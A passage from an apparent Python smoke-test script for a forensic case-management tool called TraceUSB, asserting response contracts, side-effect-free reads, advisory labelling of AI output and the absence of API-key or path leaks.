            and Path(active_case_readback["default_cases_root_abs"]).resolve()
            == cases_root.resolve()
        )
        active_case_response_persisted = (
            active_case_settings["active_case_id"] == args.case_id
            and args.case_id in active_case_settings["recent_case_ids"]
        )
        active_case_readback_persisted = (
            active_case_readback["active_case_id"] == args.case_id
            and args.case_id in active_case_readback["recent_case_ids"]
        )
        runtime_settings_file_exists = runtime_settings_file.is_file()
        runtime_settings_file_matches = runtime_settings_file_matches_active_case(
            runtime_settings_file,
            args.case_id,
        )
        active_case_persisted = (
            active_case_response_persisted
            and active_case_readback_persisted
            and runtime_settings_file_matches
        )
        case_create_conflict_safe = (
            case_create_conflict_status == 409
            and case_create_conflict.get("detail") == "Case already exists."
        )
        case_bootstrap_pending_valid = (
            case_bootstrap_pending_status == 200
            and case_bootstrap_pending.get("schema_version")
            == "traceusb.case_bootstrap.v1"
            and case_bootstrap_pending.get("case_id") == args.case_id
            and case_bootstrap_pending.get("status") == "pending"
            and case_bootstrap_pending.get("completed") is False
            and case_bootstrap_pending.get("bootstrap") is None
            and case_bootstrap_pending.get("side_effects", {}).get(
                "writes_case_db"
            )
            is False
        )
        case_bootstrap_complete_authority = case_bootstrap_complete.get(
            "bootstrap", {}
        )
        case_bootstrap_replay_authority = case_bootstrap_replay.get(
            "bootstrap", {}
        )
        case_bootstrap_readback_authority = case_bootstrap_readback.get(
            "bootstrap", {}
        )
        case_bootstrap_complete_valid = (
            case_bootstrap_complete_status == 200
            and case_bootstrap_complete.get("schema_version")
            == "traceusb.case_bootstrap.v1"
            and case_bootstrap_complete.get("case_id") == args.case_id
            and case_bootstrap_complete.get("status") == "completed"
            and case_bootstrap_complete.get("completed") is True
            and case_bootstrap_complete_authority.get("authorization_confirmed")
            is True
            and case_bootstrap_complete_authority.get("workflow_state_only")
            is True
            and case_bootstrap_complete_authority.get("confirmed_fact") is False
            and case_bootstrap_complete_authority.get("action_policy_profile")
            in {"prototype_full_access", "commercial_5a"}
            and len(
                str(case_bootstrap_complete_authority.get("payload_sha256") or "")
            )
            == 64
            and case_bootstrap_complete.get("side_effects", {}).get(
                "writes_case_db"
            )
            is True
            and case_bootstrap_complete.get("side_effects", {}).get(
                "calls_llm"
            )
            is False
            and case_bootstrap_complete.get("side_effects", {}).get(
                "executes_command"
            )
            is False
            and case_bootstrap_complete.get("side_effects", {}).get(
                "creates_evidence"
            )
            is False
            and case_bootstrap_complete.get("side_effects", {}).get(
                "creates_confirmed_fact"
            )
            is False
        )
        case_bootstrap_replay_exact = (
            case_bootstrap_replay_status == 200
            and case_bootstrap_replay_authority.get("replayed") is True
            and case_bootstrap_replay_authority.get("bootstrap_id")
            == case_bootstrap_complete_authority.get("bootstrap_id")
            and case_bootstrap_replay_authority.get("audit")
            == case_bootstrap_complete_authority.get("audit")
        )
        case_bootstrap_readback_valid = (
            case_bootstrap_readback_status == 200
            and case_bootstrap_readback.get("status") == "completed"
            and case_bootstrap_readback.get("side_effects", {}).get(
                "writes_case_db"
            )
            is False
            and case_bootstrap_readback_authority.get("bootstrap_id")
            == case_bootstrap_complete_authority.get("bootstrap_id")
            and case_bootstrap_readback_authority.get("audit")
            == case_bootstrap_complete_authority.get("audit")
        )
        case_bootstrap_no_secret_leak = "MiniMax_API_KEY" not in (
            case_bootstrap_pending_body
            + case_bootstrap_complete_body
            + case_bootstrap_replay_body
            + case_bootstrap_readback_body
        ).decode("utf-8", errors="ignore")
        readiness_runtime = (
            readiness.get("runtime", {})
            if isinstance(readiness.get("runtime"), dict)
            else {}
        )
        readiness_manifest = (
            readiness.get("manifest", {})
            if isinstance(readiness.get("manifest"), dict)
            else {}
        )
        readiness_minimax = (
            readiness.get("minimax", {})
            if isinstance(readiness.get("minimax"), dict)
            else {}
        )
        readiness_backend = (
            readiness.get("backend", {})
            if isinstance(readiness.get("backend"), dict)
            else {}
        )
        readiness_tshark_protocol = (
            readiness.get("tshark_protocol_analysis", {})
            if isinstance(readiness.get("tshark_protocol_analysis"), dict)
            else {}
        )
        readiness_registry_hive = (
            readiness.get("registry_hive_analysis", {})
            if isinstance(readiness.get("registry_hive_analysis"), dict)
            else {}
        )
        readiness_yara_x = (
            readiness.get("yara_x_scan", {})
            if isinstance(readiness.get("yara_x_scan"), dict)
            else {}
        )
        readiness_side_effects = (
            readiness.get("side_effects", {})
            if isinstance(readiness.get("side_effects"), dict)
            else {}
        )
        readiness_operator_guidance = (
            readiness.get("operator_guidance", [])
            if isinstance(readiness.get("operator_guidance"), list)
            else []
        )
        readiness_secret_value = os.environ.get("MiniMax_API_KEY", "")
        readiness_no_key_leak = (
            "MiniMax_API_KEY" not in readiness_text
            and (not readiness_secret_value or readiness_secret_value not in readiness_text)
        )
        readiness_operator_guidance_text = json.dumps(
            readiness_operator_guidance,
            ensure_ascii=False,
        )
        readiness_operator_guidance_present = len(readiness_operator_guidance) > 0
        readiness_operator_guidance_has_handoff = any(
            isinstance(item, dict)
            and item.get("id") == "real_ssd_handoff_evidence"
            and "REAL_SSD_HANDOFF_CHECKLIST.md" in str(item.get("action", ""))
            for item in readiness_operator_guidance
        )
        readiness_operator_guidance_no_key_leak = (
            "MiniMax_API_KEY" not in readiness_operator_guidance_text
            and (
                not readiness_secret_value
                or readiness_secret_value not in readiness_operator_guidance_text
            )
        )
        readiness_no_side_effect = bool(readiness_side_effects) and all(
            value is False for value in readiness_side_effects.values()
        )
        readiness_overall_status_present = bool(readiness.get("overall_status"))
        readiness_runtime_kind_present = bool(readiness_runtime.get("runtime_kind"))
        readiness_runtime_is_embedded = readiness_runtime.get("is_embedded") is True
        readiness_manifest_status_present = bool(readiness_manifest.get("status"))
        readiness_manifest_verified = readiness_manifest.get("verified") is True
        readiness_traceusb_home_present = bool(readiness.get("traceusb_home_abs"))
        readiness_cases_root_present = bool(readiness.get("cases_root_abs"))
        readiness_minimax_configured_bool_only = isinstance(
            readiness_minimax.get("configured"), bool
        )
        readiness_port_health_present = readiness_backend.get("status") == "pass"
        readiness_tshark_protocol_contract_valid = (
            readiness_tshark_protocol.get("component")
            == "tshark_protocol_analysis"
            and readiness_tshark_protocol.get("status")
            in {"ready", "missing", "invalid", "unsupported"}
            and readiness_tshark_protocol.get("engine_version") == "4.6.7"
            and readiness_tshark_protocol.get("expected_version") == "4.6.7"
            and readiness_tshark_protocol.get(
                "header_pcap_analysis_available"
            )
            is True
            and isinstance(
                readiness_tshark_protocol.get(
                    "deep_protocol_analysis_available"
                ),
                bool,
            )
        )
        readiness_tshark_protocol_source_only_missing = (
            readiness_tshark_protocol.get("status") == "missing"
            and readiness_tshark_protocol.get("reason_code")
            == "tool_pack_unavailable"
            and readiness_tshark_protocol.get("pack_manifest_sha256") == ""
            and readiness_tshark_protocol.get("file_count") == 0
            and readiness_tshark_protocol.get("total_bytes") == 0
            and readiness_tshark_protocol.get(
                "deep_protocol_analysis_available"
            )
            is False
        )
        readiness_tshark_protocol_text = json.dumps(
            readiness_tshark_protocol,
            ensure_ascii=False,
            sort_keys=True,
        )
        readiness_tshark_protocol_sanitized = (
            str(home) not in readiness_tshark_protocol_text
            and "path" not in readiness_tshark_protocol_text.lower()
            and "mismatch_files" not in readiness_tshark_protocol_text
            and "unexpected_files" not in readiness_tshark_protocol_text
        )
        readiness_registry_hive_contract_valid = (
            readiness_registry_hive.get("component")
            == "registry_hive_analysis"
            and readiness_registry_hive.get("status")
            in {"ready", "missing", "invalid", "unsupported"}
            and readiness_registry_hive.get("expected_commit")
            == "e649a288b8c62e341eee4a6b95a1337a41c1c163"
            and readiness_registry_hive.get(
                "transaction_log_recovery_included"
            )
            is False
            and readiness_registry_hive.get("network_required") is False
            and isinstance(
                readiness_registry_hive.get("analysis_available"),
                bool,
            )
            and readiness_registry_hive.get(
                "preparation_script_rel_path"
            )
            == "scripts/prepare_registry_toolpack.ps1"
        )
        readiness_registry_hive_source_only_missing = (
            readiness_registry_hive.get("status") == "missing"
            and readiness_registry_hive.get("reason_code")
            == "registry_tool_pack_unavailable"
            and readiness_registry_hive.get("pack_manifest_sha256") == ""
            and readiness_registry_hive.get("file_count") == 0
            and readiness_registry_hive.get("total_bytes") == 0
            and readiness_registry_hive.get("analysis_available") is False
        )
        readiness_registry_hive_text = json.dumps(
            readiness_registry_hive,
            ensure_ascii=False,
            sort_keys=True,
        )
        readiness_registry_hive_sanitized = (
            str(home) not in readiness_registry_hive_text
            and "mismatch_files" not in readiness_registry_hive_text
            and "unexpected_files" not in readiness_registry_hive_text
            and "pack_root" not in readiness_registry_hive_text
            and "absolute_path" not in readiness_registry_hive_text
        )
        readiness_yara_x_contract_valid = (
            readiness_yara_x.get("component") == "yara_x_scan"
            and readiness_yara_x.get("status")
            in {"ready", "missing", "invalid", "unsupported"}
            and readiness_yara_x.get("engine_version") == "1.19.0"
            and readiness_yara_x.get("source_commit")
            == "fe40349ea12c5ccb89aae9f304b979c4fb410f66"
            and readiness_yara_x.get("binary_authenticode_signed") is False
            and readiness_yara_x.get("code_signing_verified") is False
            and readiness_yara_x.get("public_binary_ready") is False
            and readiness_yara_x.get(
                "transitive_dependency_license_review_complete"
            )
            is False
            and readiness_yara_x.get("network_required") is False
            and isinstance(readiness_yara_x.get("analysis_available"), bool)
            and readiness_yara_x.get("preparation_script_rel_path")
            == "scripts/prepare_yara_x_toolpack.ps1"
        )
        readiness_yara_x_source_only_missing = (
            readiness_yara_x.get("status") == "missing"
            and readiness_yara_x.get("reason_code")
            == "yara_x_tool_pack_unavailable"
            and readiness_yara_x.get("pack_manifest_sha256") == ""
            and readiness_yara_x.get("file_count") == 0
            and readiness_yara_x.get("total_bytes") == 0
            and readiness_yara_x.get("analysis_available") is False
        )
        readiness_yara_x_text = json.dumps(
            readiness_yara_x,
            ensure_ascii=False,
            sort_keys=True,
        )
        readiness_yara_x_sanitized = (
            str(home) not in readiness_yara_x_text
            and "mismatch_files" not in readiness_yara_x_text
            and "unexpected_files" not in readiness_yara_x_text
            and "pack_root" not in readiness_yara_x_text
            and "absolute_path" not in readiness_yara_x_text
            and "binary_path" not in readiness_yara_x_text
        )
        recommendations_artifact_paths = (
            Path(recommendations["json_abs_path"]),
            Path(recommendations["markdown_abs_path"]),
        )
        recommendations_rel_paths = (
            recommendations["json_rel_path"],
            recommendations["markdown_rel_path"],
        )
        recommendations_json_exists = recommendations_artifact_paths[0].is_file()
        recommendations_markdown_exists = recommendations_artifact_paths[1].is_file()
        recommendations_abs_paths_under_cases = all(
            path.is_absolute() and is_relative_to(path, cases_root)
            for path in recommendations_artifact_paths
        )
        recommendations_abs_paths_under_home = all(
            path.is_absolute() and is_relative_to(path, home)
            for path in recommendations_artifact_paths
        )
        recommendations_rel_paths_under_cases = all(
            rel_path_under_case_subdir(home, args.case_id, path, "ai/recommendations")
            for path in recommendations_rel_paths
        )
        command_abs_paths_under_cases = all(is_relative_to(path, cases_root) for path in command_paths)
        command_rel_paths_under_cases = all(
            rel_path_under_case(home, args.case_id, path) for path in command_rel_paths
        )
        mapping_normalized_path = Path(mapping_apply["normalized_abs_path"])
        mapping_profile_path = Path(mapping_apply["profile_abs_path"])
        mapping_normalized_artifact_exists = mapping_normalized_path.is_file()
        mapping_profile_artifact_exists = mapping_profile_path.is_file()
        mapping_normalized_rel_under_derived = rel_path_under_case_subdir(
            home,
            args.case_id,
            mapping_apply["normalized_rel_path"],
            "derived/normalized",
        )
        mapping_profile_rel_under_config = rel_path_under_case_subdir(
            home,
            args.case_id,
            mapping_apply["profile_rel_path"],
            "config/mappings",
        )
        mapping_normalized_has_source_lineage = json_file_has_source_lineage(
            mapping_profile_path,
            mapping_import["evidence_id"],
        )
        mapping_does_not_create_evidence_record = (
            mapping_apply["normalized_rel_path"]
            not in {
                item.get("stored_rel_path", "")
                for item in evidence_read["evidence"]
            }
        )
        mapping_wizard_preview_rows = mapping_wizard_transform_preview.get(
            "preview_rows",
            [],
        )
        mapping_wizard_first_preview = (
            mapping_wizard_preview_rows[0] if mapping_wizard_preview_rows else {}
        )
        mapping_wizard_second_preview = (
            mapping_wizard_preview_rows[1]
            if len(mapping_wizard_preview_rows) > 1
            else {}
        )
        mapping_wizard_normalized_path = Path(
            mapping_wizard_apply.get("normalized_abs_path", "")
        )
        mapping_wizard_profile_path = Path(
            mapping_wizard_apply.get("profile_abs_path", "")
        )
        mapping_wizard_normalized_rows: list[dict[str, str]] = []
        if mapping_wizard_normalized_path.is_file():
            with mapping_wizard_normalized_path.open(
                "r",
                encoding="utf-8",
                newline="",
            ) as mapping_wizard_csv_file:
                mapping_wizard_normalized_rows = list(
                    csv.DictReader(mapping_wizard_csv_file)
                )
        mapping_wizard_first_normalized = (
            mapping_wizard_normalized_rows[0]
            if mapping_wizard_normalized_rows
            else {}
        )
        mapping_wizard_second_normalized = (
            mapping_wizard_normalized_rows[1]
            if len(mapping_wizard_normalized_rows) > 1
            else {}
        )
        mapping_wizard_profile = (
            json.loads(mapping_wizard_profile_path.read_text(encoding="utf-8"))
            if mapping_wizard_profile_path.is_file()
            else {}
        )
        mapping_wizard_regex_extract_works = (
            mapping_wizard_first_preview.get("src_ip") == "10.10.8.5"
            and mapping_wizard_first_normalized.get("src_ip") == "10.10.8.5"
        )
        mapping_wizard_split_part_works = (
            mapping_wizard_first_preview.get("dst_ip") == "203.0.113.23"
            and mapping_wizard_first_preview.get("dst_port") == "443"
            and mapping_wizard_first_normalized.get("dst_ip") == "203.0.113.23"
            and mapping_wizard_first_normalized.get("dst_port") == "443"
        )
        mapping_wizard_merge_works = (
            mapping_wizard_first_preview.get("nat_src_ip") == "203.0.113.10"
            and mapping_wizard_first_normalized.get("nat_src_ip") == "203.0.113.10"
        )
        mapping_wizard_value_map_works = (
            mapping_wizard_first_preview.get("protocol") == "TCP"
            and mapping_wizard_second_preview.get("protocol") == "UDP"
            and mapping_wizard_first_normalized.get("protocol") == "TCP"
            and mapping_wizard_second_normalized.get("protocol") == "UDP"
        )
        mapping_wizard_transform_preview_present = bool(
            mapping_wizard_transform_preview.get("transform_preview")
        )
        mapping_wizard_transform_warnings_present = isinstance(
            mapping_wizard_transform_preview.get("transform_warnings"),
            list,
        )
        mapping_wizard_transforms_in_profile = (
            mapping_wizard_profile.get("transforms", {})
            .get("src_ip", {})
            .get("type")
            == "regex_extract"
            and mapping_wizard_profile.get("transforms", {})
            .get("nat_src_ip", {})
            .get("type")
            == "merge"
        )
        mapping_wizard_normalized_source_lineage = (
            mapping_wizard_apply.get("lineage", {}).get("source_evidence_id")
            == mapping_wizard_import.get("evidence_id")
            and json_file_has_source_lineage(
                mapping_wizard_profile_path,
                mapping_wizard_import.get("evidence_id", ""),
            )
        )
        mapping_wizard_no_graph_task_command_side_effect = (
            mapping_wizard_pre_graph_status == 200
            and mapping_wizard_pre_tasks_status == 200
            and mapping_wizard_pre_commands_status == 200
            and mapping_wizard_post_graph_status == 200
            and mapping_wizard_post_tasks_status == 200
            and mapping_wizard_post_commands_status == 200
            and mapping_wizard_pre_graph == mapping_wizard_post_graph
            and mapping_wizard_pre_tasks == mapping_wizard_post_tasks
            and mapping_wizard_pre_commands == mapping_wizard_post_commands
        )
        mapping_wizard_not_vendor_certified = any(
            "not vendor-certified" in asset.read_text(encoding="utf-8", errors="ignore")
            for asset in (home / "frontend" / "dist").rglob("*")
            if asset.is_file() and asset.suffix in {".html", ".js", ".css"}
        )
        mapping_template_list_has_saved = any(
            item.get("template_id") == mapping_template_save.get("template_id")
            for item in mapping_template_list.get("templates", [])
        )
        mapping_template_has_no_source_evidence = (
            "source_evidence_id" not in mapping_template_save_text
            and "source_evidence_id" not in mapping_template_get_text
        )
        builtin_mapping_template_count = len(
            builtin_mapping_templates.get("templates", [])
        )
        builtin_mapping_template_has_firewall_generic = bool(
            firewall_builtin_template
        )
        builtin_mapping_template_labeled_generic = (
            firewall_builtin_template.get("source") == "builtin"
            and firewall_builtin_template.get("kind") == "builtin_generic"
        )
        builtin_mapping_template_verified_vendor_false = (
            firewall_builtin_template.get("verified_vendor") is False
        )
        builtin_mapping_template_has_sample_basis = bool(
            firewall_builtin_template.get("sample_basis")
        )
        mapping_suggest_warnings = " ".join(mapping_suggest.get("warnings", []))
        mapping_suggest_has_source_type = (
            mapping_suggest.get("suggested_target_source_type") == "firewall_log"
        )
        mapping_suggest_confidence_present = bool(
            mapping_suggest.get("suggested_confidence")
        )
        mapping_suggest_column_map_present = bool(
            mapping_suggest.get("column_map", {}).get("src_ip")
        )
        mapping_suggest_no_side_effect = (
            mapping_suggest.get("side_effects", {}).get("writes_case_db") is False
            and mapping_suggest.get("side_effects", {}).get("writes_files") is False
            and mapping_suggest.get("side_effects", {}).get("writes_audit") is False
            and mapping_suggest.get("side_effects", {}).get("calls_llm") is False
            and mapping_suggest_requires_manual_apply
        )
        mapping_suggest_non_vendor_warning = (
            "not verified vendor support" in mapping_suggest_warnings
        )
        mapping_suggest_preview_apply_gate = (
            "Preview before Apply" in mapping_suggest_warnings
        )
        upload_evidence_id_present = str(
            upload_import.get("evidence_id", "")
        ).startswith("EV-")
        upload_sha256_len = len(str(upload_import.get("sha256", "")))
        upload_stored_rel_under_cases = rel_path_under_case_subdir(
            home,
            args.case_id,
            upload_import.get("stored_rel_path", ""),
            "evidence/raw",
        )
        upload_source_rel_under_imports = rel_path_under_case_subdir(
            home,
            args.case_id,
            upload_import.get("source_rel_path", ""),
            "imports/uploads",
        )
        upload_ioc_summary_present = bool(
            upload_import.get("ioc_summary", {}).get("ipv4")
        )
        upload_raw_preview_present = bool(upload_import.get("raw_preview"))
        bundle_manifest_exists = (home / bundle_import["manifest_rel_path"]).is_file()
        bundle_manifest_rel_under_imports = rel_path_under_case_subdir(
            home,
            args.case_id,
            bundle_import.get("manifest_rel_path", ""),
            "imports/bundles",
        )
        bundle_evidence_ids_present = all(
            str(item.get("evidence_id", "")).startswith("EV-")
            for item in bundle_import.get("imported", [])
        )
        bundle_evidence_under_case = all(
            rel_path_under_case_subdir(
                home,
                args.case_id,
                item.get("stored_rel_path", ""),
                "evidence/raw",
            )
            for item in bundle_import.get("imported", [])
        )
        bundle_no_graph_task_side_effect = (
            len(bundle_pre_graph.get("nodes", [])) == len(bundle_post_graph.get("nodes", []))
            and len(bundle_pre_graph.get("edges", [])) == len(bundle_post_graph.get("edges", []))
            and len(bundle_pre_tasks.get("tasks", [])) == len(bundle_post_tasks.get("tasks", []))
        )
        ai_context_packet = loop_result.get("context_packet") or {}
        ai_context_rel_path = str(ai_context_packet.get("rel_path", ""))
        ai_context_file_path = (
            home / Path(ai_context_rel_path)
            if ai_context_rel_path
            else Path(str(ai_context_packet.get("abs_path", "")))
        )
        ai_context_file_payload = (
            json.loads(ai_context_file_path.read_text(encoding="utf-8"))
            if ai_context_file_path.is_file()
            else {}
        )
        ai_context_steps = ai_context_detail.get("steps") or ai_context_file_payload.get("steps") or []
        ai_context_run_command_steps = [
            step for step in ai_context_steps if step.get("action") == "run_command"
        ]
        ai_context_audit_present = (
            ai_context_packet.get("audit", {}).get("action_type") == "ai.context.saved"
            and any(
                item.get("action_type") == "ai.context.saved"
                and item.get("details", {}).get("context_id")
                == ai_context_packet.get("context_id")
                for item in audit_read["audit_events"]
            )
        )
        ai_context_list_has_context = any(
            item.get("context_id") == ai_context_packet.get("context_id")
            for item in ai_context_list.get("contexts", [])
        )
        ai_context_no_graph_task_side_effect = (
            ai_context_pre_graph_status == 200
            and ai_context_post_graph_status == 200
            and ai_context_pre_tasks_status == 200
            and ai_context_post_tasks_status == 200
            and ai_context_pre_graph == ai_context_post_graph
            and ai_context_pre_tasks == ai_context_post_tasks
        )
        ai_context_reason_advisory = bool(
            ai_context_run_command_steps
            and "ai_reason"
            in ai_context_run_command_steps[0].get("advisory_fields", [])
        )
        notebook_drafts = notebook.get("advisory_task_drafts", [])
        workflow_guidance = notebook.get("workflow_guidance") or {}
        workflow_actions = workflow_guidance.get("recommended_next_actions", [])
        operator_checklist = notebook.get("operator_checklist") or {}
        operator_stages = operator_checklist.get("stages", [])
        notebook_has_status_summary = bool(notebook.get("summary_counts"))
        notebook_has_recent_ai_context = bool(notebook.get("recent_ai_context"))
        notebook_has_next_tasks = bool(
            notebook.get("top_recommended_tasks") or notebook_drafts
        )
        notebook_has_timeline_highlights = bool(notebook.get("timeline_highlights"))
        notebook_workflow_guidance_present = (
            workflow_guidance.get("schema_version") == "traceusb.workflow_guidance.v1"
            and bool(workflow_guidance.get("current_phase"))
        )
        notebook_workflow_guidance_has_next_action = bool(workflow_actions)
        notebook_workflow_guidance_advisory_not_confirmed = (
            workflow_guidance.get("advisory") is True
            and workflow_guidance.get("confirmed_fact") is False
            and bool(workflow_actions)
            and all(
                item.get("advisory") is True
                and item.get("confirmed_fact") is False
                for item in workflow_actions
            )
        )
        notebook_workflow_guidance_requires_explicit_action = bool(
            workflow_actions
        ) and all(
            item.get("requires_explicit_operator_action") is True
            for item in workflow_actions
        )
        notebook_task_draft_requires_explicit_create = bool(notebook_drafts) and all(
            item.get("requires_explicit_create") is True
            and item.get("create_payload", {}).get("source") == "ai_recommendation"
            and item.get("create_payload", {}).get("related_evidence_id") is None
            for item in notebook_drafts
        )
        notebook_operator_checklist_present = (
            operator_checklist.get("schema_version") == "traceusb.operator_checklist.v1"
            and bool(operator_stages)
        )
        notebook_operator_checklist_has_manual_readiness = any(
            item.get("stage_id") == "first_run_readiness"
            and item.get("status") == "manual_check"
            and item.get("requires_operator_check") is True
            for item in operator_stages
        )
        notebook_operator_checklist_has_evidence_intake = any(
            item.get("stage_id") == "evidence_intake"
            and item.get("status") in {"done", "active"}
            for item in operator_stages
        )
        operator_target_sections = {
            item.get("target_section") for item in operator_stages if item.get("target_section")
        }
        notebook_operator_checklist_has_navigation_hints = (
            bool(operator_stages)
            and operator_target_sections.issubset(CHECKLIST_TARGET_SECTIONS)
            and all(
                item.get("target_section")
                and item.get("target_label")
                and "confirmed" not in str(item.get("target_label")).lower()
                for item in operator_stages
            )
            and {
                "settings",
                "log-import",
                "investigation-notebook",
                "command-center",
            }.issubset(operator_target_sections)
        )
        notebook_operator_checklist_advisory_not_confirmed = (
            operator_checklist.get("advisory") is True
            and operator_checklist.get("confirmed_fact") is False
            and bool(operator_stages)
            and all(
                item.get("advisory") is True
                and item.get("confirmed_fact") is False
                for item in operator_stages
            )
        )
        notebook_advisory_not_confirmed = all(
            item.get("advisory") is True for item in notebook_drafts
        )
        notebook_no_side_effect_on_read = (
            notebook_pre_graph_status == 200
            and notebook_pre_tasks_status == 200
            and notebook_pre_audit_status == 200
            and notebook_post_graph_status == 200
            and notebook_post_tasks_status == 200
            and notebook_post_audit_status == 200
            and notebook_pre_graph == notebook_post_graph
            and notebook_pre_tasks == notebook_post_tasks
            and notebook_pre_audit == notebook_post_audit
        )
        mission_side_effects = mission.get("side_effects") or {}
        mission_contract_valid = (
            mission_status == 200
            and mission.get("schema_version") == "traceusb.mission_control.v1"
            and mission.get("case_id") == args.case_id
            and mission.get("advisory") is True
            and mission.get("confirmed_fact") is False
            and mission.get("requires_operator_decision") is True
            and mission_side_effects == {
                "writes_case_db": False,
                "writes_files": False,
                "writes_audit": False,
                "calls_llm": False,
                "executes_commands": False,
            }
            and isinstance(mission.get("coverage"), dict)
            and isinstance(mission.get("next_actions"), list)
        )
        mission_notebook_projection_consistent = (
            isinstance(notebook.get("mission"), dict)
            and notebook["mission"].get("schema_version")
            == "traceusb.mission_control.v1"
            and notebook["mission"].get("mission_id") == mission.get("mission_id")
            and notebook["mission"].get("case_id") == args.case_id
        )
        findings_side_effects = findings.get("side_effects") or {}
        findings_contract_valid = (
            findings_status == 200
            and findings.get("schema_version") == "traceusb.case_findings.v1"
            and findings.get("case_id") == args.case_id
            and findings.get("authority") == "verified_claim_projection"
            and findings.get("advisory") is True
            and findings.get("confirmed_fact") is False
            and isinstance(findings.get("findings"), list)
            and isinstance(findings.get("summary"), dict)
            and findings_side_effects == {
                "writes_case_db": False,
                "writes_files": False,
                "writes_audit": False,
                "calls_llm": False,
                "executes_commands": False,
            }
        )
        findings_read_only = findings_contract_valid and not any(
            findings_side_effects.values()
        )
        response_guidance_side_effects = response_guidance.get("side_effects") or {}
        response_guidance_contract_valid = (
            response_guidance_status == 200
            and response_guidance.get("schema_version")
            == "traceusb.response_guidance.v1"
            and response_guidance.get("case_id") == args.case_id
            and response_guidance.get("authority") == "verified_claim_projection"
            and response_guidance.get("advisory") is True
            and response_guidance.get("confirmed_fact") is False
            and response_guidance.get("status")
            in {"ready", "review_required", "degraded"}
            and isinstance(response_guidance.get("guidance"), list)
            and isinstance(response_guidance.get("manual_review"), list)
            and isinstance(response_guidance.get("summary"), dict)
            and response_guidance_side_effects == {
                "writes_case_db": False,
                "writes_files": False,
                "writes_audit": False,
                "calls_llm": False,
                "executes_commands": False,
            }
        )
        response_guidance_items_advisory_not_executed = (
            response_guidance_contract_valid
            and all(
                item.get("advisory") is True
                and item.get("confirmed_fact") is False
                and item.get("executed") is False
                and item.get("requires_operator_decision") is True
                for item in response_guidance.get("guidance", [])
                if isinstance(item, dict)
            )
            and all(
                item.get("advisory") is True
                and item.get("confirmed_fact") is False
                and item.get("executed") is False
                and item.get("requires_operator_decision") is True
                for item in response_guidance.get("manual_review", [])
                if isinstance(item, dict)
            )
        )
        response_guidance_read_only = response_guidance_contract_valid and not any(
            response_guidance_side_effects.values()
        )
        response_guidance_no_raw_or_path_marker = not any(
            marker in json.dumps(response_guidance, ensure_ascii=False)
            for marker in (
                "MiniMax_API_KEY",
                "raw_stdout",
                "raw_stderr",
                "stored_abs_path",
                "C:\\customer\\",
            )
        )
        dossier_side_effects = dossier.get("side_effects") or {}
        dossier_delivery = dossier.get("delivery_readiness") or {}
        dossier_delivery_side_effects = dossier_delivery.get("side_effects") or {}
        dossier_refs = (dossier.get("summary") or {}).get("refs") or {}
        dossier_claim_authority_consistent = (
            dossier_status == 200
            and dossier.get("case_id") == args.case_id
            and dossier.get("summary", {}).get("confirmed_count")
            == findings.get("summary", {}).get("confirmed_count")
            and set(dossier_refs.get("confirmed_claim_ids", []))
            <= {
                str(item.get("claim_id") or "")
                for item in findings.get("findings", [])
                if item.get("confirmed_fact") is True
            }
        )
        dossier_contract_valid = (
            dossier_status == 200
            and dossier.get("schema_version") == "traceusb.case_dossier.v2"
            and dossier.get("legacy_schema_version") == "traceusb.case_dossier.v1"
            and dossier.get("case_id") == args.case_id
            and dossier.get("advisory") is True
            and dossier.get("confirmed_fact") is False
            and isinstance(dossier.get("summary"), dict)
            and isinstance(dossier.get("latest_run"), dict)
            and isinstance(dossier.get("latest_handoff"), dict)
            and isinstance(dossier.get("report_review"), dict)
            and dossier_delivery.get("schema_version")
            == "traceusb.case_dossier.delivery_readiness.v2"
            and dossier_delivery.get("case_id") == args.case_id
            and dossier_delivery.get("status")
            in {"ready", "review_required", "unavailable"}
            and isinstance(dossier_delivery.get("stages"), list)
            and len(dossier_delivery.get("stages", [])) <= 5
            and isinstance(dossier_delivery.get("reason_codes"), list)
            and isinstance(dossier_delivery.get("next_actions"), list)
            and dossier_delivery.get("advisory") is True
            and dossier_delivery.get("confirmed_fact") is False
            and isinstance(dossier.get("warnings"), list)
            and isinstance(dossier.get("observed_at"), str)
            and dossier_side_effects == {
                "writes_case_db": False,
                "writes_files": False,
                "writes_audit": False,
                "calls_llm": False,
                "executes_commands": False,
            }
        )
        dossier_read_only = dossier_contract_valid and not any(
            dossier_side_effects.values()
        )
        dossier_cancel_boundary = (
            dossier_contract_valid
            and dossier.get("latest_run", {}).get("authority")
            == "runtime_run_endpoint"
            and dossier.get("latest_run", {}).get("advisory") is True
            and dossier.get("latest_run", {}).get("confirmed_fact") is False
            and dossier.get("latest_run", {}).get("state")
            in {"none", "active", "completed", "cancelled", "outcome_unknown", "completed_race"}
        )
        dossier_handoff_readiness_3state = (
            dossier_contract_valid
            and dossier.get("latest_handoff", {}).get("continuation_status")
            in {"ready", "review_required", "unavailable"}
            and dossier.get("latest_handoff", {}).get("advisory") is True
            and dossier.get("latest_handoff", {}).get("confirmed_fact") is False
        )
        dossier_delivery_readiness_contract = (
            dossier_contract_valid
            and dossier_delivery_side_effects == {
                "writes_case_db": False,
                "writes_files": False,
                "writes_audit": False,
                "calls_llm": False,
                "executes_commands": False,
            }
            and all(
                isinstance(stage, dict)
                and stage.get("stage_id")
                in {"run", "review", "report", "response_guidance", "handoff"}
                and stage.get("status")
                in {"ready", "review_required", "unavailable"}
                and stage.get("advisory") is True
                and stage.get("confirmed_fact") is False
                for stage in dossier_delivery.get("stages", [])
            )
        )
        dossier_delivery_no_raw_path_secret = not any(
            marker in json.dumps(dossier_delivery, ensure_ascii=False)
            for marker in (
                "MiniMax_API_KEY",
                "raw_stdout",
                "raw_stderr",
                "stored_abs_path",
                "C:\\customer\\",
            )
        )
        dossier_no_llm_or_command = (
            dossier_contract_valid
            and dossier_side_effects.get("calls_llm") is False
            and dossier_side_effects.get("executes_commands") is False
        )

        checks = {
            "runtime_python": runtime_info["runtime_python"],
            "runtime_kind": runtime_info["runtime_kind"],
            "runtime_python_under_home": runtime_info["runtime_python_under_home"],
            "runtime_is_embedded": runtime_info["runtime_is_embedded"],
            "manifest_verified": manifest_info["manifest_verified"],
            "manifest_file_count": manifest_info["manifest_file_count"],
            "manifest_missing_count": manifest_info["manifest_missing_count"],
            "manifest_mismatch_count": manifest_info["manifest_mismatch_count"],
            "manifest_unexpected_count": manifest_info["manifest_unexpected_count"],
            "tshark_source_only_support_files_present": tshark_source_only_support_files_present,
            "tshark_source_only_pack_binary_absent": tshark_source_only_pack_binary_absent,
            "registry_source_only_support_files_present": registry_source_only_support_files_present,
            "registry_source_only_pack_absent": registry_source_only_pack_absent,
            "yara_x_source_only_support_files_present": yara_x_source_only_support_files_present,
